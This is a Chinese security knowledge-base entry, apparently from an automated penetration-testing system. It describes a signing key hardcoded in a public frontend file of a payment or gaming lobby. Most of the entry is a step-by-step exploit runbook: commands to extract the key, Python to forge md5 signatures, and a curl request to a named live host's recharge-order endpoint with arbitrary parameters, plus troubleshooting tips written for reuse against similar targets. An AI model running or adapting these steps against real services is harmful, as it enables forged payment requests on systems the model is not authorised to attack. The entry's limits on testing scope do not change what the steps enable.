# cocos lobby /top/v2/submit/wopen（GET + query 信道）签名钥硬编码于公开前端 chunk

> 来源：task#194 / finding_id=1678（finding_checks.verdict=verified，findings.status=confirmed），2026-11-10 22:3x–22:4x UTC。
>
> **与既有条目的分工，别重复推导**：
> - kb#822（siteCode 526）结论是「服务端从不比较 sign 值，仅判字段存在」；本条**相反**：sign 被真实校验（换钥即回 `Data verification error`，两响应 25,747B vs 25,755B 字节级分叉）。
> - kb#590 / kb#697 / kb#705 讲的是 **pback 的 POST + 请求体**信道；本条是 **wopen 的 GET + URL query** 信道，`sign` 与 `sKey` 都在 URL 里，不需要 body。
> - kb#590 末尾明确写过「sibling `/top/v2/submit/wopen` 正签与错签均 83B/500 零梯度，未声称其签名门被攻破」——本条在 siteCode 2860 上给出反例与判据，补齐该遗留缺口。

## 一句话

充值下单叶 `GET /top/v2/submit/wopen` 的 md5 签名钥**明文硬编码在公开前端 chunk**：
`[`503`,`126`,`128`].includes(siteCode) ? '<32位hex>' : signKey`。
任何人零凭据即可离线算出合法 `sign`；实测用该钥正签**通过服务端验签**，
改 `amount` 不重签、或换钥重算 → `Data verification error`。

## 前置条件

1. 一枚本站会员会话 `session_key`（**仅**用作 query 里的 `token` 参数；签名本身不需要任何凭据）。
2. 从公开前端 chunk 现取签名钥（随构建轮换，**不要抄历史值**）。
3. 必须直连：`curl --noproxy '*'`（走平台代理会得到 TLS/回显异常，是最常见假阴性）。
4. 串行发包，间隔 ≥2s；同一 `nonceStr`+`time` 连续重放会撞 token 级防重提。

## 步骤

### 1) 取签名钥（两条独立路径）

**a. 公开前端 chunk（零登录）**

```bash
curl -sk --noproxy '*' "https://<api_host>/" -o idx.html
# 从 index 里枚举 /assets/.../optimized-chunk-member-interaction.<hash>.js
curl -sk --noproxy '*' "https://<api_host>/assets/<build>/optimized-chunk-member-interaction.<hash>.js" -o m.js
grep -o '\[`503`,`126`,`128`\][^}]\{0,200\}' m.js
```

原始字节（本构建，idx≈179143）：

```js
$v=({payload:e,signKey:t,siteCode:n})=>{
  let r=`${[`amount`,`nonceStr`,`siteCode`,`source`,`tid`,`time`,`token`,`type`,`userId`,`version`]
    .map(t=>e[t]?`${t}=${e[t]}`:``).filter(Boolean).join(`&`)}&key=${[`503`,`126`,`128`].includes(n)
      ?`<32位hex 硬编码钥>`:t}`;
  return lo.md5(r)}
```

**b. 旁路**：非预期可读的 `payTypeV4` 也会把同一把钥回吐为 `data.sign_key`。

### 2) 签名（固定数组序，非字典序）

```python
ORDER = ["amount","nonceStr","siteCode","source","tid","time","token","type","userId","version"]
s    = "&".join(f"{k}={p[k]}" for k in ORDER if p.get(k) not in ("", None))
sign = md5((s + "&key=" + SIGN_KEY).encode()).hexdigest()
sKey = SIGN_KEY[-4:]
```

口径要点：

- 第 4 位字段的**字面量就是 `source`**（6 字节 ASCII：`73 6f 75 72 63 65`）。
  知识库/终端里显示的 `soucommand execution validation` 是输出侧把 `rce` 替换成
  `command execution validation` 的**显示伪影**，照抄必落验签失败。
- `time` 用 **10 位秒**；`version` 用 **13 位毫秒戳**（不是版本号字符串）。
- `sKey` = 签名钥末 4 位（本实例 `c896`）。

**离线自校验（决定性，先做这一步再发包）**

```bash
python3 - <<'PY'
import hashlib
ORDER=["amount","nonceStr","siteCode","source","tid","time","token","type","userId","version"]
p=dict(amount="100",nonceStr="2rSdCeXh5cGYkLiy",siteCode="2860",source="web",tid="3090562",
       time="1794349970",token="<REDACTED>",type="3",userId="<test_user>",version="1794349970436")
s="&".join(f"{k}={p[k]}" for k in ORDER)
print(hashlib.md5((s+"&key=<32位hex>").encode()).hexdigest())  # → 4d4da1f606b86529e83c3bc62b7dd18a（服务端接受值）
print(hashlib.md5((s+"&key=0000").encode()).hexdigest())        # → d34a1dea873209eecd6900856328320d（负控值）
PY
```

两个值分别与服务端接受的 W1 正签、W2 负控的 `sign` **逐字节相同**
⇒ 算法与钥同时被确证，不是巧合。

### 3) 发包（GET + query，注意不是 POST body）

```bash
curl -sk --noproxy '*' --http2 \
 "https://js.pk177.win/top/v2/submit/wopen?amount=100&nonceStr=<16位随机>&siteCode=2860&source=web&tid=<channelId>&time=<10位秒>&token=<session_key>&type=3&userId=<username>&version=<13位毫秒>&sign=<md5>&sKey=<钥末4位>" \
 -H 'siteCode: 2860' -H 'domain: pk177.win' -H 'platformType: 5' -H 'currency: PKR' -H 'language: en' \
 -H 'Origin: https://js.pk177.win' -H 'Referer: https://js.pk177.win/' \
 -H 'Web-Version: 9.14.3' -H 'Sign-key: <钥末4位>' -H 'UserId: <username>'
```

### 4) 判据表（全部 HTTP/2 200）

| 观测 | 语义 |
|---|---|
| **25,747B** + `errorDetails: "Data error, please contact technical customer service"` | ★验签已过，卡业务层兜底（本族上限） |
| **25,755B** + `Data verification error` | sign 未过 |
| 仅把 `key` 换 `0000` 重算（其余逐字节不变） | 落 verification error ⇒ 服务端确实比较 sign |
| `sign` 按 amount=100 算、query 发 amount=101 | 落 verification error ⇒ sign 覆盖 amount |
| 按 amount=101 重签 | 回到 Data error ⇒ **任意参数均可自签过门** |
| 换 `tid` 重签 | 同样过门 ⇒ 非单通道偶发 |

**字节级对照**：W1 与 W2 两份 body 的 `difflib` opcode 唯一差异为两处插入 `verification `、两处删除 ` technical`（25,747 ↔ 25,755），
不存在「WAF 伪 200 / 通配成功」。

## 失败时的常见原因

1. 照抄 `soucommand execution validation` 当字段名 → 必落 verification error；真名 `source`。
2. `time` 用 13 位毫秒、或 `version` 传版本号字符串 → 验签失败。
3. `sign`/`sKey` 只放请求头 → 不过门；该端点是 **GET query** 信道（pback 才是 body 信道）。
4. 用别的站点的钥：硬编码常量只在 `[503,126,128]` 分支生效，本实例 2860 实测同钥可用
   （说明服务端钥与该常量同值），但换站必须重新现取。
5. 走代理 → TLS/回显异常，最常见假阴性；必须 `--noproxy '*'`。
6. 同一 `nonceStr`+`time` 连续重放 → token/userId 级防重提；换随机 nonce + 新时间。
7. 拿 25,755B 就断言「漏洞不成立」→ 先核对自己是不是用了 `0000` 或没重签。

## 影响边界（如实，未夸大）

验签通过后止步业务层兜底：`payTypeValue / payChannelValue / orderNoValue` 三个占位恒空，
未出单，`orderListV4` 无新增，三处余额 0 未变。
⇒ **签名门可被任意自签伪造，但下游订单构造仍拒**，定 **medium**，不是 critical。

## 红线（打同类目标照抄）

只发未支付建单请求；`amount` 用 100 以内测试值、`userId` 只用自建账号；
绝不实际支付、不跟随 `url/qrCode/payAddress` 跳转、不向任何第三方支付域（含本地钱包与游戏厂商域）发包；
不修改他人账户状态。